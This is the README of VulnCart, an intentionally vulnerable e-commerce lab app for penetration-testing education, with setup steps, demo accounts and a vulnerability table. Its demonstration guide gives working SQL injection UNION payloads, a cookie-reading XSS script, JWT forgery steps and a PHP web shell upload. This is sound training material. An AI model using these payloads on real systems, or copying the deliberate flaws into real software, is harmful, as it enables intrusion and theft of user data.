# VulnCart 🛒

> **Intentionally vulnerable e-commerce application for penetration testing education.**

VulnCart is a realistic full-stack e-commerce web application built to demonstrate OWASP Top 10 vulnerabilities in a controlled educational environment. It looks and functions like a real production site — vulnerabilities must be discovered through professional pentesting methodology using Burp Suite.

---

## ⚠️ Legal Disclaimer

This application contains **intentional security vulnerabilities** for **educational purposes only**.

- ✅ Use only in isolated lab environments
- ✅ Use for cybersecurity education and training
- ✅ Use for authorized penetration testing demonstrations
- ❌ **DO NOT deploy on public servers**
- ❌ **DO NOT use in production**
- ❌ **DO NOT use against systems without explicit authorization**

---

## 📋 Table of Contents

- [Tech Stack](#tech-stack)
- [Quick Start (Local)](#quick-start-local)
- [Docker Setup](#docker-setup)
- [Demo Accounts](#demo-accounts)
- [Vulnerability Overview](#vulnerability-overview)
- [Demonstration Guide](#demonstration-guide)
- [Burp Suite Setup](#burp-suite-setup)

---

## Tech Stack

| Layer      | Technology                          |
|------------|-------------------------------------|
| Frontend   | React 18, Vite, TailwindCSS, Axios  |
| Backend    | Node.js, Express                    |
| Database   | SQLite (better-sqlite3)             |
| Auth       | JWT (HS256)                         |
| Upload     | Multer                              |
| Container  | Docker + Docker Compose             |

---

## Quick Start (Local)

### Prerequisites

- Node.js 18+ 
- npm or yarn

### Backend Setup

```bash
cd vulncart/backend
npm install
node database/seed.js     # Creates DB and populates demo data
npm start                 # Runs on http://localhost:5000
# or: npm run dev         # With nodemon auto-reload
```

### Frontend Setup

```bash
cd vulncart/frontend
npm install
npm run dev               # Runs on http://localhost:3000
```

The Vite dev server proxies all `/api` requests to `localhost:5000` automatically.

---

## Docker Setup

```bash
cd vulncart
docker-compose up --build
```

- Frontend: http://localhost:3000
- Backend API: http://localhost:5000

---

## Demo Accounts

| Role  | Email                     | Password     |
|-------|---------------------------|--------------|
| Admin | admin@vulncart.com        | Admin@2024!  |
| User  | alice@example.com         | password123  |
| User  | john.doe@gmail.com        | john1234     |
| User  | sarah.smith@yahoo.com     | sarah456     |

---

## Vulnerability Overview

| #  | Vulnerability               | Endpoint                          | Severity |
|----|-----------------------------|-----------------------------------|----------|
| 1  | SQL Injection (Login)       | POST /api/auth/login              | Critical |
| 2  | SQL Injection (Search)      | GET /api/products/search?q=       | Critical |
| 3  | IDOR (Orders)               | GET /api/orders/:id               | High     |
| 4  | IDOR (Invoice)              | GET /api/orders/:id/invoice       | High     |
| 5  | Broken Access Control       | GET /api/admin/users              | Critical |
| 6  | Broken Access Control       | GET /api/admin/orders             | High     |
| 7  | Stored XSS                  | POST /api/reviews → Admin panel   | High     |
| 8  | Reflected XSS               | GET /api/products/search          | Medium   |
| 9  | Weak JWT                    | POST /api/auth/login              | High     |
| 10 | Sensitive Data Exposure     | GET /api/debug/config             | Critical |
| 11 | Sensitive Data Exposure     | GET /backups/db_backup_2024.txt   | Critical |
| 12 | Security Misconfiguration   | Stack traces in errors            | Medium   |
| 13 | Missing Rate Limiting       | POST /api/auth/login              | Medium   |
| 14 | Weak File Upload            | POST /api/upload/avatar           | Medium   |

---

## Burp Suite Setup

1. Open Burp Suite → Proxy → Options
2. Set listener to `127.0.0.1:8080`
3. In your browser, set HTTP proxy to `127.0.0.1:8080`
4. Install Burp CA certificate in browser
5. Browse to `http://localhost:3000`
6. Turn Intercept ON when ready to capture requests

---

## Demonstration Guide

### Demo 1: SQL Injection (Search)

**Goal:** Extract user data from the database via search parameter injection.

1. Login as `alice@example.com / password123`
2. Search for any product (e.g., "headphones")
3. In Burp Suite, find the request: `GET /api/products/search?q=headphones`
4. Send to Repeater
5. Modify the `q` parameter:

```
# Basic injection - returns all products
GET /api/products/search?q=' OR '1'='1

# UNION-based - extract all users
GET /api/products/search?q=' UNION SELECT id,email,password,name,role,phone,avatar,created_at,reset_token,is_active,null,null FROM users--

# Extract specific data
GET /api/products/search?q=' UNION SELECT 1,email,password,name,role,phone,7,8,9,10,11,12 FROM users--
```

**Expected Result:** User table data including email addresses and password hashes returned in product fields.

---

### Demo 2: IDOR (Order Access)

**Goal:** Access another user's order data by manipulating the order ID.

1. Login as `alice@example.com / password123`
2. Go to Orders → click on any order (e.g., Order #1001)
3. Note the URL: `/orders/1001`
4. Observe the API request: `GET /api/orders/1001`
5. In Burp Repeater, change to: `GET /api/orders/1004`

**Expected Result:** John Doe's full order details, including name, email, phone, shipping address, and items — despite being logged in as Alice.

**Invoice IDOR:**
```
GET /api/orders/1006/invoice    # Access Sarah's invoice as Alice
```

---

### Demo 3: Broken Access Control (Admin API)

**Goal:** Access admin endpoints without admin privileges.

**Scenario A — No auth required:**
```
# Remove Authorization header entirely
GET /api/admin/users
```
Returns all users including password hashes — no token required.

**Scenario B — Regular user accesses admin data:**
```
# Use alice's JWT token (role: user)
GET /api/admin/orders
Authorization: Bearer <alice_jwt_token>
```
Returns all orders from all customers.

---

### Demo 4: Stored XSS

**Goal:** Inject a persistent script payload into the admin review panel.

1. Login as `alice@example.com`
2. Go to any product page
3. Submit a review with this comment:
```html
<script>alert('XSS by Alice - Cookie: ' + document.cookie)</script>
```
4. In Burp, confirm the POST /api/reviews request carried the raw payload
5. Login as `admin@vulncart.com`
6. Go to Admin Dashboard → Reviews
7. Observe the API response from `GET /api/admin/reviews` contains the raw script tag

---

### Demo 5: Sensitive Data Exposure

**Goal:** Find exposed credentials and configuration.

```bash
# Debug config endpoint — no auth required
GET /api/debug/config

# Returns: JWT secret, DB path, admin credentials, Stripe key

# Public backup file
GET /backups/db_backup_2024.txt

# Returns: plaintext credentials, user dump, payment records
```

---

### Demo 6: Weak JWT — Privilege Escalation

**Goal:** Forge a JWT token with admin role using the exposed weak secret.

1. Get the JWT secret from `/api/debug/config`: `vulncart_secret_2024`
2. Get your regular user token from login response
3. Decode at jwt.io, change `"role": "user"` to `"role": "admin"`
4. Re-sign with secret `vulncart_secret_2024`
5. Use the forged token to access admin endpoints

---

### Demo 7: File Upload Bypass

**Goal:** Upload a non-image file disguised as an image.

1. Create a file named `shell.php` with content: `<?php system($_GET['cmd']); ?>`
2. Go to Profile → click avatar
3. Intercept the multipart upload in Burp
4. In the Content-Disposition header, change filename to `shell.php`
5. Change Content-Type to `image/jpeg`
6. Forward the request — upload succeeds

---

## Project Structure

```
vulncart/
├── frontend/
│   ├── src/
│   │   ├── components/       # Navbar, Footer, ProductCard
│   │   ├── context/          # AuthContext, CartContext
│   │   └── pages/            # All page components
│   ├── Dockerfile
│   ├── nginx.conf
│   └── package.json
├── backend/
│   ├── database/
│   │   ├── db.js             # Schema + DB connection
│   │   └── seed.js           # Demo data + backup file
│   ├── middleware/
│   │   └── auth.js           # JWT middleware (weak secret)
│   ├── routes/
│   │   ├── auth.js           # [VULN] SQLi login
│   │   ├── products.js       # [VULN] SQLi search, reflected XSS
│   │   ├── orders.js         # [VULN] IDOR
│   │   ├── admin.js          # [VULN] Broken access control
│   │   ├── reviews.js        # [VULN] Stored XSS
│   │   ├── upload.js         # [VULN] Weak file validation
│   │   ├── cart.js
│   │   ├── coupons.js
│   │   └── users.js
│   ├── server.js             # [VULN] Debug endpoints, verbose errors
│   ├── Dockerfile
│   └── package.json
├── docs/
├── report/
├── docker-compose.yml
└── README.md
```
